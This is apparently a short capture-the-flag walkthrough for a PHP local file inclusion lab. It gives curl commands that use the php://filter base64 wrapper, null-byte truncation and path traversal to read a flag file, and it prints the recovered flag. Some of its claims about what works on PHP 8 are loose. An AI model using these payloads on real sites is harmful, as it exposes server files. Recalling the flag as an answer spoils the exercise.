# Scenario 086 — LFI via php://filter

The include appends `.php`, so direct `/flag.txt` doesn't include. Use the filter wrapper to read arbitrary files in base64:

```
curl 'http://localhost:8086/?page=php://filter/convert.base64-encode/resource=/flag'
# (the resource will be /flag with .php appended -> read /flag.php; instead use:)
curl 'http://localhost:8086/?page=php://filter/read=convert.base64-encode/resource=/flag.txt%00'
```

Decoding the base64 output reveals `FLAG{8c7d3cb2891c33ae577834ac01eec46f}`.

(Null-byte truncation may not work on PHP 8 — alternative is wrapping with `data://` or chained filters; e.g.
`?page=php://filter/convert.base64-encode/resource=../../../flag.txt%23`.)
